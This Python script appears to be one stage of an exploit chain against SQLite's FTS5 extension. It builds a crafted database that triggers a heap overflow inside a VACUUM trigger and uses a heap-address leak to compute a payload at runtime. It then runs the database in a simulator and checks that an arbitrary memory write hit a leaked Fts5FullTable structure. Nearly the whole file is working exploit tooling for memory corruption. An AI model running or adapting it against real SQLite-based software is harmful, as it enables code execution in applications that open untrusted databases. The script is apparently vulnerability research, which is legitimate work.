#!/usr/bin/env python3
"""exp_dyn.py - step 2: fce5 bin-1024 overflow + dynamic payload inside the
VACUUM trigger (vtabs `tx`/`ty` created in vacuum_db, shadow tables filled by
the trigger from main copies, payload page computed at runtime from the
`bytecode()` heap leak).

Builds the source DB with gen_pw (placeholder payload), then gen_dyn_fce5,
then runs sim_arb and reports the interesting lines + the output DB's pwn rows.

usage: exp_dyn.py [--mode dyn|static] [--nrow 2] [--target 0x40] [--marker 0x1234ABCD]
"""
import argparse, os, sqlite3, subprocess, sys
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import gen_pw, mkprog, gen_dyn_fce5

WORK = os.environ.get('WORK', '/tmp/arb-write')
SIM = os.path.join(WORK, 'sim_arb')


def run(mode='dyn', nrow=2, target=0x40, marker=0x1234ABCD, tag='dyn', p2=301, kind='write'):
    src = os.path.join(WORK, 'src_%s.db' % tag)
    db = os.path.join(WORK, '%s.db' % tag)
    outdb = os.path.join(WORK, 'o%s.db' % tag)
    gen_pw.build(src, gen_dyn_fce5.placeholder_payload(p2, kind), 42, 1016, None)
    gen_dyn_fce5.build(src, db, mode=mode, nrow=nrow, target=target, marker=marker, kind=kind)
    env = dict(os.environ, NB_SETCOOKIE='1', NB_FTSTAB='1')
    p = subprocess.run([SIM, 'run', db, outdb], capture_output=True, text=True, env=env, timeout=90)
    keep = ('VACUUM main INTO', 'NBSETCOOKIE', 'NBFTSTAB', 'NBSEGV', 'XZOVERFLOW')
    print('=== %s (mode=%s nrow=%d target=%#x marker=%#x) exit=%d' % (tag, mode, nrow, target, marker, p.returncode))
    for l in (p.stdout + p.stderr).splitlines():
        if any(k in l for k in keep):
            print(' ', l[:220])
    # output DB: pwn rows
    try:
        c = sqlite3.connect(outdb)
        for t in ('pwn',):
            try:
                print('  %s rows:' % t, c.execute('SELECT * FROM %s' % t).fetchall()[:6])
            except Exception as e:
                print('  %s: %s' % (t, e))
        c.close()
    except Exception as e:
        print('  out db: %s' % e)
    open(os.path.join(WORK, '%s.err' % tag), 'w').write(p.stderr)
    open(os.path.join(WORK, '%s.out' % tag), 'w').write(p.stdout)
    # verification (write mode): iSavepoint of the leaked Fts5FullTable == (leak_low + marker) & 0xffffffff
    if kind in ('write', 'write8'):
        import re
        m = re.search(r'NBFTSTAB_DUMP\(segv\) i=0 ptr=(0x[0-9a-f]+) iSavepoint=([0-9a-f]+) pad=([0-9a-f]+)', p.stderr)
        if m:
            ptr = int(m.group(1), 16)
            isv = int(m.group(2), 16)
            pad = int(m.group(3), 16)
            want = ((ptr & 0xffffffff) + marker) & 0xffffffff
            ok = (isv == want)
            msg = '  VERIFY ft=%#x iSavepoint=%08x want=%08x -> %s' % (ptr, isv, want, 'OK' if ok else 'FAIL')
            if kind == 'write8':
                ok = ok and (pad == 0xDEADBEEF)
                msg += ' | pad(+0x44)=%08x want=deadbeef -> %s' % (pad, 'OK' if pad == 0xDEADBEEF else 'FAIL')
            print(msg)
        else:
            print('  VERIFY: no NBFTSTAB_DUMP(segv) found')
    return p


if __name__ == '__main__':
    ap = argparse.ArgumentParser()
    ap.add_argument('--mode', default='dyn')
    ap.add_argument('--nrow', type=int, default=2)
    ap.add_argument('--target', type=lambda x: int(x, 0), default=0x40)
    ap.add_argument('--marker', type=lambda x: int(x, 0), default=0x1234ABCD)
    ap.add_argument('--tag', default='dyn')
    ap.add_argument('--kind', default='write')
    a = ap.parse_args()
    run(a.mode, a.nrow, a.target, a.marker, a.tag, 301, a.kind)
